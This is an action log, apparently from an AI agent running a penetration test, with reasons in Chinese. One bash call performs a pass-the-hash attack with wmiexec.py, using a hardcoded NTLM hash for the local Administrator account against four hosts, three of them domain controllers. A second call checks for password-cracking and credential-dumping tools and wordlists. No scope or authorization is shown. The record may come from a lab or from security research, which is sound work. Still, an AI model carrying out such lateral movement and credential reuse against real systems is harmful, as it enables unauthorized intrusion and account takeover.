# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试哈希复用并检查离线破解工具","directly_call_tool_params_group":[{"identifier":"hash_reuse_test","params":{"accepted-exit-codes":"0","command":"H=aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4; for ip in 192.168.56.23 192.168.56.10 192.168.56.11 192.168.56.12; do echo \"########## $ip ##########\"; timeout 60 python3 ~/.local/bin/wmiexec.py -hashes $H Administrator@$ip 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -4; done","timeout":300},"reason":"测试同一本地 Administrator 哈希在 .23 与三台 DC 上的复用","tool_name":"bash"},{"identifier":"crack_tools_check","params":{"accepted-exit-codes":"0","command":"for t in john hashcat pypykatz minikerberos-getTGT; do p=$(command -v $t 2\u003e/dev/null); echo \"$t -\u003e ${p:-MISS}\"; done; python3 -c \"import pypykatz; print('pypykatz module OK')\" 2\u003e\u00261 | tail -1; python3 -c \"import minikerberos; print('minikerberos module OK')\" 2\u003e\u00261 | tail -1; ls /usr/share/wordlists 2\u003e/dev/null | head","timeout":60},"reason":"检查 john/hashcat/pypykatz/minikerberos 与字典可用性","tool_name":"bash"}],"identifier":"hash_reuse_and_crack_tools"}
```

